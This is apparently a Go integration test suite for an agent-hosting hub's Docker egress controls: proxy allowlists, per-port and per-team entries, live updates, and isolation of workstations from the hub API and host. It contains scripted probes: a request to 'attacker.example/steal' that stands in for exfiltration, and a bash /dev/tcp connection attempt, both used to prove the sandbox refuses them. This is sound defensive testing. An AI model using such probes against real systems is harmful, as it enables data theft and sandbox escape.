//go:build integration

package itest

import (
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"os/exec"
	"slices"
	"strings"
	"testing"
	"time"

	dockerruntime "github.com/enes-alatas/rulo/internal/runtime/docker"
)

// dockerEgressAllowlist is the evidence #193 asked for: from inside a
// workstation, a host off the allowlist is refused and one on it is reached.
// Two loops of the same fleet, behind the same proxy, so the difference
// between them is the allowlist and nothing else.
func dockerEgressAllowlist(t *testing.T) {
	allowed := startHostReachableServer(t)

	// The stand-in host is allowlisted the way an operator would allowlist
	// one: by entry, host and port together.
	s := startDockerServer(t, t.TempDir(),
		"--egress-allow", fmt.Sprintf("host.docker.internal:%d", allowed))
	s.createLoop("wsegress", nil)
	view := s.loop("wsegress")
	cleanupWorkstation(t, view.ID)

	// The proxy holds the gateway alias (that is how a loop reaches the hub),
	// so a server on the operator's own machine stands in for "a host we
	// permit" without the test needing the internet. The
	// probe is scripted rather than messaged: a directive only acts when the
	// fake is running it as its own turn, not when it arrives as text.
	s.scriptLoop("wsegress", fmt.Sprintf("!get http://host.docker.internal:%d/ok\n", allowed))
	s.message("wsegress", "reach out")
	reached := s.waitTurn("wsegress", 90*time.Second, func(tr turn) bool {
		return strings.Contains(tr.ResultText, "get http://host.docker.internal")
	})
	if !strings.Contains(reached.ResultText, "200 OK") {
		t.Fatalf("an allowlisted host must be reachable through the proxy, got:\n%s", reached.ResultText)
	}

	// A second loop for the second probe: a loop's script is one line for
	// every turn of its life, so two probes are two loops.
	s.createLoop("wsblocked", nil)
	cleanupWorkstation(t, s.loop("wsblocked").ID)
	s.scriptLoop("wsblocked", "!get http://attacker.example/steal\n")
	s.message("wsblocked", "reach out")
	refused := s.waitTurn("wsblocked", 90*time.Second, func(tr turn) bool {
		return strings.Contains(tr.ResultText, "attacker.example")
	})
	if !strings.Contains(refused.ResultText, "403 Forbidden") {
		t.Fatalf("a host off the allowlist must be refused, got:\n%s", refused.ResultText)
	}

	// And the allowlist is host *and* port: the same gateway that answered on
	// the entry's port is refused on another, so an entry the fleet needs —
	// the hub's — is not a tunnel to ssh or a database on the operator's
	// machine.
	s.createLoop("wsport", nil)
	cleanupWorkstation(t, s.loop("wsport").ID)
	s.scriptLoop("wsport", "!get http://host.docker.internal:22/\n")
	s.message("wsport", "reach out")
	otherPort := s.waitTurn("wsport", 90*time.Second, func(tr turn) bool {
		return strings.Contains(tr.ResultText, "host.docker.internal:22")
	})
	if !strings.Contains(otherPort.ResultText, "403 Forbidden") {
		t.Fatalf("an allowlisted host on another port must be refused, got:\n%s", otherPort.ResultText)
	}

	// The refusal has to be the network's doing, not the proxy's goodwill:
	// the workstation is on an internal network, which has no route out at
	// all, so a client that ignores HTTP_PROXY gets nowhere either. The
	// network is the loop's own, shared with the proxy alone, so no other
	// workstation sees its traffic to the proxy; and with NET_RAW dropped
	// it cannot forge packets to pose as the proxy either.
	for _, name := range []string{"wsegress", "wsblocked"} {
		id := s.loop(name).ID
		want := egressTestWall + "-loop-" + id
		network, err := dockerInspect(
			"{{range $net, $_ := .NetworkSettings.Networks}}{{$net}} {{end}}", "rulo-ws-"+id)
		if err != nil || strings.TrimSpace(network) != want {
			t.Fatalf("%s's workstation networks = %q (%v), want only %q", name, network, err, want)
		}
		out, err := exec.Command("docker", "network", "inspect", "--format",
			"{{.Internal}} {{range $_, $member := .Containers}}{{$member.Name}} {{end}}", want).CombinedOutput()
		fields := strings.Fields(string(out))
		if err != nil || len(fields) != 3 || fields[0] != "true" ||
			!slices.Contains(fields, "rulo-ws-"+id) || !slices.Contains(fields, egressTestWall+"-proxy") {
			t.Fatalf("%s's network = %q (%v), want internal, with its workstation and the proxy alone", name, out, err)
		}
		capDrop, err := dockerInspect("{{.HostConfig.CapDrop}}", "rulo-ws-"+id)
		if err != nil || !strings.Contains(capDrop, "NET_RAW") {
			t.Fatalf("%s's workstation drops %q (%v), want NET_RAW among them", name, capDrop, err)
		}
	}
}

// startHostReachableServer serves 200 on every path, bound to every interface
// so a container reaching the host gateway finds it — the harness's own API
// listens on loopback only, which nothing inside the wall can reach.
func startHostReachableServer(t *testing.T) int {
	t.Helper()
	listener, err := net.Listen("tcp", "0.0.0.0:0")
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))
	srv.Listener.Close()
	srv.Listener = listener
	srv.Start()
	t.Cleanup(srv.Close)
	return listener.Addr().(*net.TCPAddr).Port
}

// dockerWorkstationCannotReachTheAPI is the L1 safety claim itself (#238):
// from inside a real workstation, behind the real wall, the hub's loop-facing
// port answers and the hub's API port does not exist as a destination. The
// probe runs as the loop's own turn, which is the position an attacker
// steering a loop would actually be in.
func dockerWorkstationCannotReachTheAPI(t *testing.T) {
	s := startDockerServer(t, t.TempDir())

	// The API port is on no allowlist, so the proxy refuses it before it
	// dials anything: the loop never gets to find out the API is unauthenticated.
	s.createLoop("wsapi", nil)
	cleanupWorkstation(t, s.loop("wsapi").ID)
	s.scriptLoop("wsapi", fmt.Sprintf("!get http://host.docker.internal:%s/api/loops\n", s.port(s.baseURL)))
	s.message("wsapi", "reach the hub")
	api := s.waitTurn("wsapi", 90*time.Second, func(tr turn) bool {
		return strings.Contains(tr.ResultText, "/api/loops")
	})
	if !strings.Contains(api.ResultText, "403 Forbidden") {
		t.Fatalf("a workstation must not reach the hub's API port, got:\n%s", api.ResultText)
	}

	// The MCP port is allowlisted, because a loop that cannot reach it cannot
	// take a turn. The 404 is the proof of both halves at once: the request
	// got through the wall to the hub's own process, and that process routes
	// no API path here.
	s.createLoop("wsmcp", nil)
	cleanupWorkstation(t, s.loop("wsmcp").ID)
	s.scriptLoop("wsmcp", fmt.Sprintf("!get http://host.docker.internal:%s/api/loops\n", s.port(s.mcpURL)))
	s.message("wsmcp", "reach the hub")
	viaMCPPort := s.waitTurn("wsmcp", 90*time.Second, func(tr turn) bool {
		return strings.Contains(tr.ResultText, "/api/loops")
	})
	if !strings.Contains(viaMCPPort.ResultText, "404 Not Found") {
		t.Fatalf("the mcp port must be reachable and serve no API, got:\n%s", viaMCPPort.ResultText)
	}

	// Reachable is not the claim; usable is. This loop makes the call its own
	// runner configured for it — an MCP send_message to the endpoint the hub
	// handed it — so the port that answers 404 for an API path answers the
	// one thing it is there for, through the wall and the default allowlist
	// entry rather than anything this test arranged.
	s.createLoop("wssend", nil)
	cleanupWorkstation(t, s.loop("wssend").ID)
	s.scriptLoop("wssend", `!send {"destination":"control_room","text":"through the wall"}`+"\n")
	s.message("wssend", "say something")
	sent := s.waitTurn("wssend", 90*time.Second, func(tr turn) bool {
		return strings.Contains(tr.ResultText, "sent") || strings.Contains(tr.ResultText, "send error")
	})
	if !strings.Contains(sent.ResultText, "sent") || strings.Contains(sent.ResultText, "send error") {
		t.Fatalf("a workstation must reach the hub's MCP endpoint, got:\n%s", sent.ResultText)
	}
}

// dockerLoopReachesItsMCPServerThroughTheHub is #622's evidence behind the
// wall: a docker loop calls an attached http MCP server through the hub's
// loop listener, the server never sees the loop's hub token, and the
// server's host is never opened to the workstation, which reaching it
// directly shows. The hub dials the server at the docker bridge's gateway,
// an address off loopback, as it would a server on the network; the
// connection carries no secret, because plain http off the host may not.
func dockerLoopReachesItsMCPServerThroughTheHub(t *testing.T) {
	tracker := startBrokeredServer(t, "0.0.0.0:0")
	// started first, since it skips the row on a host without docker,
	// where looking the gateway up would fail it instead
	s := startDockerServer(t, t.TempDir())
	out, err := exec.Command("docker", "network", "inspect", "bridge", "--format", "{{(index .IPAM.Config 0).Gateway}}").CombinedOutput()
	gateway := strings.TrimSpace(string(out))
	if err != nil || net.ParseIP(gateway) == nil {
		t.Fatalf("docker bridge gateway = %q (%v)", gateway, err)
	}
	s.mustJSON("POST", "/api/connections", map[string]any{
		"name": "tracker", "kind": "mcp-server",
		"config": map[string]any{"transport": "http", "url": fmt.Sprintf("http://%s/mcp", net.JoinHostPort(gateway, fmt.Sprint(tracker.port)))},
	}, nil)
	s.createLoop("wsholder", nil)
	cleanupWorkstation(t, s.loop("wsholder").ID)
	s.mustJSON("PUT", "/api/loops/wsholder/connections/tracker", nil, nil)

	s.scriptLoop("wsholder", "!mcp tracker ping\n")
	s.message("wsholder", "call it")
	called := s.waitTurn("wsholder", 90*time.Second, func(tr turn) bool { return strings.HasPrefix(tr.ResultText, "mcp tracker:") })
	if called.ResultText != "mcp tracker: pong" {
		t.Fatalf("a docker loop must reach its server through the hub, got:\n%s", called.ResultText)
	}
	for _, auth := range tracker.seen() {
		if auth != "" {
			t.Fatalf("the server was sent Authorization %q, want none: the loop's hub token is the hub's alone", auth)
		}
	}

	s.scriptLoop("wsholder", fmt.Sprintf("!get http://host.docker.internal:%d/mcp\n", tracker.port))
	s.message("wsholder", "reach out")
	direct := s.waitTurn("wsholder", 90*time.Second, func(tr turn) bool { return strings.Contains(tr.ResultText, "get http://host.docker.internal") })
	if !strings.Contains(direct.ResultText, "403 Forbidden") {
		t.Fatalf("the server's host must stay closed to the workstation, got:\n%s", direct.ResultText)
	}
}

// dockerEgressHostsApplyLive is #542's evidence: an extra host added
// through the settings API lets a loop's next request through the running
// proxy, and removing it refuses the one after, with no hub restart and the same proxy
// container throughout. The host is under .invalid, so a request the
// allowlist lets through fails at the proxy's resolver (502) and one it
// refuses never gets that far (403): the status code is the allowlist's
// answer, without the test needing the internet.
func dockerEgressHostsApplyLive(t *testing.T) {
	s := startDockerServer(t, t.TempDir())
	s.createLoop("wslive", nil)
	cleanupWorkstation(t, s.loop("wslive").ID)
	// Scripted once: setting the script again would end the session (#609),
	// and its handoff turn would run the same request a second time.
	s.scriptLoop("wslive", "!get http://pkg.spool-itest.invalid/\n")
	// reach counts only a turn begun after it is called, so an earlier turn
	// that ran the same request cannot answer for this one (#655).
	reach := func() turn {
		t.Helper()
		earlier := map[string]bool{}
		for _, tr := range s.turns("wslive") {
			earlier[tr.ID] = true
		}
		s.message("wslive", "reach out")
		return s.waitTurn("wslive", 90*time.Second, func(tr turn) bool {
			return !earlier[tr.ID] && strings.Contains(tr.ResultText, "pkg.spool-itest.invalid")
		})
	}
	before := reach()
	if !strings.Contains(before.ResultText, "403 Forbidden") {
		t.Fatalf("a host on no list must be refused, got:\n%s", before.ResultText)
	}
	proxyID, err := dockerInspect("{{.Id}}", egressTestWall+"-proxy")
	if err != nil {
		t.Fatal(err)
	}

	type egressView struct {
		Enforced bool `json:"enforced"`
		BuiltIn  []struct {
			Hosts []string `json:"hosts"`
		} `json:"built_in"`
		Extra     []string `json:"extra"`
		ChangedAt int64    `json:"changed_at"`
		AppliedAt int64    `json:"applied_at"`
	}
	// An entry with a port of its own opens that port alone (#2022), so the
	// request, on port 80, is still refused by a proxy that holds it.
	var onPort egressView
	s.mustJSON("POST", "/api/settings/egress/hosts", map[string]string{"host": "pkg.spool-itest.invalid:5432"}, &onPort)
	if len(onPort.Extra) != 1 || onPort.Extra[0] != "pkg.spool-itest.invalid:5432" || onPort.AppliedAt < onPort.ChangedAt {
		t.Fatalf("view after adding a host with a port = %+v, want it listed and taken by the running proxy", onPort)
	}
	if ported := reach(); !strings.Contains(ported.ResultText, "403 Forbidden") {
		t.Fatalf("a host opened on 5432 must stay refused on 80, got:\n%s", ported.ResultText)
	}
	s.mustJSON("DELETE", "/api/settings/egress/hosts/pkg.spool-itest.invalid:5432", nil, nil)
	var added egressView
	s.mustJSON("POST", "/api/settings/egress/hosts", map[string]string{"host": "PKG.spool-itest.invalid"}, &added)
	if !added.Enforced || len(added.Extra) != 1 || added.Extra[0] != "pkg.spool-itest.invalid" {
		t.Fatalf("view after the add = %+v, want the canonical host, enforced", added)
	}
	if added.AppliedAt < added.ChangedAt {
		t.Fatalf("applied_at %d before changed_at %d: a running proxy must take the list in the request", added.AppliedAt, added.ChangedAt)
	}
	gateway := added.BuiltIn[len(added.BuiltIn)-1].Hosts
	if len(gateway) != 1 || gateway[0] != "host.docker.internal:"+s.port(s.mcpURL) {
		t.Fatalf("the last built-in group = %q, want the hub's gateway entry", gateway)
	}

	through := reach()
	if !strings.Contains(through.ResultText, "502 Bad Gateway") {
		t.Fatalf("an added host must pass the allowlist with no restart, got:\n%s", through.ResultText)
	}

	// three hosts go in one request (#2029)
	three := map[string]any{"hosts": []string{"one.spool-itest.invalid", "pkg.spool-itest.invalid", "two.spool-itest.invalid"}}
	s.mustJSON("POST", "/api/settings/egress/hosts", three, nil)
	var removed egressView
	s.mustJSON("POST", "/api/settings/egress/hosts/remove", three, &removed)
	if len(removed.Extra) != 0 {
		t.Fatalf("view after the remove = %+v, want no extra hosts", removed)
	}
	if removed.AppliedAt < removed.ChangedAt {
		t.Fatalf("applied_at %d before changed_at %d: a running proxy must drop the host in the request", removed.AppliedAt, removed.ChangedAt)
	}
	if after := reach(); !strings.Contains(after.ResultText, "403 Forbidden") {
		t.Fatalf("a removed host must be refused again, got:\n%s", after.ResultText)
	}
	if id, err := dockerInspect("{{.Id}}", egressTestWall+"-proxy"); err != nil || id != proxyID {
		t.Fatalf("proxy container %q (%v), want %q: changing the hosts must not recreate it", id, err, proxyID)
	}
}

// dockerEgressHostReachesASurvivingProxy is #657's evidence: a hub run
// whose workstation and proxy both survived from the last run, as every
// restart of a working fleet leaves them, still gets a host added on
// Settings into the proxy by the next docker wake. The run's first wake
// finds the workstation running, provisions nothing, and is the hub's first
// chance to write the proxy's file this run.
func dockerEgressHostReachesASurvivingProxy(t *testing.T) {
	dataDir := t.TempDir()
	s := startDockerServer(t, dataDir)
	s.createLoop("wssurvivor", nil)
	cleanupWorkstation(t, s.loop("wssurvivor").ID)
	s.scriptLoop("wssurvivor", "!get http://uploads.spool-itest.invalid/\n")
	s.stop()

	s = startDockerServer(t, dataDir)
	t.Cleanup(func() {
		// the proxy is shared by every row on the image: leave it as found
		s.do("DELETE", "/api/settings/egress/hosts/uploads.spool-itest.invalid", nil)
	})
	type egressView struct {
		ChangedAt int64 `json:"changed_at"`
		AppliedAt int64 `json:"applied_at"`
	}
	var added egressView
	s.mustJSON("POST", "/api/settings/egress/hosts", map[string]string{"host": "uploads.spool-itest.invalid"}, &added)

	// the first run's wake already ran the script and got 403, and its turn
	// is in the shared data dir: only a turn begun after the add counts
	earlier := map[string]bool{}
	for _, tr := range s.turns("wssurvivor") {
		earlier[tr.ID] = true
	}
	s.message("wssurvivor", "reach out")
	reached := s.waitTurn("wssurvivor", 90*time.Second, func(tr turn) bool {
		return !earlier[tr.ID] && strings.Contains(tr.ResultText, "uploads.spool-itest.invalid")
	})
	if !strings.Contains(reached.ResultText, "502 Bad Gateway") {
		t.Fatalf("a host added on Settings must pass the surviving proxy by the next wake, got:\n%s", reached.ResultText)
	}
	var after egressView
	s.mustJSON("GET", "/api/settings/egress", nil, &after)
	if after.AppliedAt < added.ChangedAt {
		t.Fatalf("applied_at %d before changed_at %d after the wake that copied the list", after.AppliedAt, added.ChangedAt)
	}
}

// A team's extra egress hosts open for its own loops alone, and a change
// holds without a restart: a host added to red's list reaches red's loop
// and is refused to a loop of no team, a loop moved into red reaches it,
// and a host taken off red's list is refused again (#1737). An allowed
// host that doesn't resolve answers 502, a refused one 403.
func dockerTeamEgressHosts(t *testing.T) {
	hub := startDockerServer(t, t.TempDir())
	hub.mustJSON("POST", "/api/teams", map[string]any{"name": "red"}, nil)
	hub.createLoop("wsred", map[string]any{"team": "red"})
	cleanupWorkstation(t, hub.loop("wsred").ID)
	hub.createLoop("wslone", nil)
	cleanupWorkstation(t, hub.loop("wslone").ID)
	// a port of its own, which is the only one the entry opens (#2022)
	const target = "red.spool-itest.invalid:5432"
	// scripted once each: setting a script again would end the session
	// (#609)
	for _, name := range []string{"wsred", "wslone"} {
		hub.scriptLoop(name, "!get http://"+target+"/\n")
	}
	reach := func(name string) string {
		t.Helper()
		earlier := map[string]bool{}
		for _, tr := range hub.turns(name) {
			earlier[tr.ID] = true
		}
		hub.message(name, "reach out")
		return hub.waitTurn(name, 90*time.Second, func(tr turn) bool {
			return !earlier[tr.ID] && strings.Contains(tr.ResultText, target)
		}).ResultText
	}
	wantStatus := func(name, status, why string) {
		t.Helper()
		if got := reach(name); !strings.Contains(got, status) {
			t.Fatalf("%s: %s must answer %s, got:\n%s", why, name, status, got)
		}
	}

	wantStatus("wsred", "403 Forbidden", "before red opens the host")
	var view struct {
		Extra []string `json:"extra"`
		Teams []struct {
			Team  string   `json:"team"`
			Extra []string `json:"extra"`
		} `json:"teams"`
	}
	hub.mustJSON("POST", "/api/settings/egress/hosts", map[string]string{"host": target, "team": "red"}, &view)
	if len(view.Extra) != 0 || len(view.Teams) != 1 || view.Teams[0].Team != "red" || !slices.Equal(view.Teams[0].Extra, []string{target}) {
		t.Fatalf("view after adding red's host = %+v, want it on red's list alone", view)
	}
	wantStatus("wsred", "502 Bad Gateway", "once red opens the host")
	wantStatus("wslone", "403 Forbidden", "a loop of no team, once red opens the host")

	hub.mustJSON("PATCH", "/api/loops/wslone", map[string]any{"team": "red"}, nil)
	wantStatus("wslone", "502 Bad Gateway", "moved into red")

	hub.mustJSON("DELETE", "/api/settings/egress/hosts/"+target+"?team=red", nil, &view)
	wantStatus("wsred", "403 Forbidden", "once red's host is removed")
}

// An admin allows a host two loops of a team asked for, and each is woken
// and told it is open: the one whose turn requests it gets through (#2046).
// An allowed host that doesn't resolve answers 502, a refused one 403.
func dockerAllowedLoopReachesItsHost(t *testing.T) {
	hub := startDockerServer(t, t.TempDir())
	hub.mustJSON("POST", "/api/teams", map[string]any{"name": "red"}, nil)
	for _, name := range []string{"wsasks", "wsjoins"} {
		hub.createLoop(name, map[string]any{"team": "red"})
		cleanupWorkstation(t, hub.loop(name).ID)
	}
	const host = "asked.spool-itest.invalid"
	hub.scriptLoop("wsasks", "!get http://"+host+"/\n")
	hub.waitTurn("wsjoins", 90*time.Second, func(turn) bool { return true })
	hub.message("wsasks", "reach out")
	hub.waitTurn("wsasks", 90*time.Second, func(done turn) bool { return strings.Contains(done.ResultText, "403 Forbidden") })

	id := hub.askEgress("wsasks", host, "to build", "created").Request
	hub.askEgress("wsjoins", host, "to build too", "joined")
	hub.mustJSON("POST", "/api/egress-requests/"+id+"/allow", map[string]string{"for": "team"}, nil)

	// nothing else speaks to either loop, so the decision is what woke it
	hub.waitTurn("wsasks", 90*time.Second, func(done turn) bool { return strings.Contains(done.ResultText, "502 Bad Gateway") })
	hub.waitTurn("wsjoins", 90*time.Second, func(done turn) bool {
		return strings.Contains(done.ResultText, "- "+host+": allowed by operator. It is open now.")
	})
}

// dockerWorkstationCannotReachTheHost: a server on every address of the
// host's answers no loop that connects to it past the proxy (#2093). The
// loop tries the first address of its own subnet, where docker puts the
// host on a network that isn't isolated. The proxy, tried the same way,
// answers: the probe itself works.
func dockerWorkstationCannotReachTheHost(t *testing.T) {
	served := startHostReachableServer(t)
	hub := startDockerServer(t, t.TempDir())
	requireIsolatedGateway(t)
	hub.createLoop("wshost", nil)
	cleanupWorkstation(t, hub.loop("wshost").ID)
	hub.scriptLoop("wshost", fmt.Sprintf(`!sh own=$(hostname -i); try() { timeout 5 bash -c "exec 3<>/dev/tcp/$1/$2" 2>/dev/null && echo "$3 reached" || echo "$3 refused"; }; `+
		`try "${own%%.*}.1" %d host; try %s-proxy 3128 proxy`, served, egressTestWall)+"\n")
	hub.message("wshost", "reach the host")
	probed := hub.waitTurn("wshost", 90*time.Second, func(tn turn) bool {
		return tn.Trigger == "message" && strings.HasPrefix(tn.ResultText, "sh: ")
	})
	if !strings.Contains(probed.ResultText, "host refused") || !strings.Contains(probed.ResultText, "proxy reached") {
		t.Fatalf("a loop must reach the proxy and not the host, got:\n%s", probed.ResultText)
	}
}

// requireIsolatedGateway skips on an engine before 28, which can't keep the
// host off a loop network; the hub warns there instead (#2093).
func requireIsolatedGateway(t *testing.T) {
	t.Helper()
	version, err := exec.Command("docker", "version", "--format", "{{.Server.Version}}").Output()
	if err != nil {
		t.Fatalf("reading the engine's version: %v", err)
	}
	if dockerruntime.ReachesTheHost(strings.TrimSpace(string(version))) {
		t.Skipf("engine %s has no isolated gateway mode", strings.TrimSpace(string(version)))
	}
}
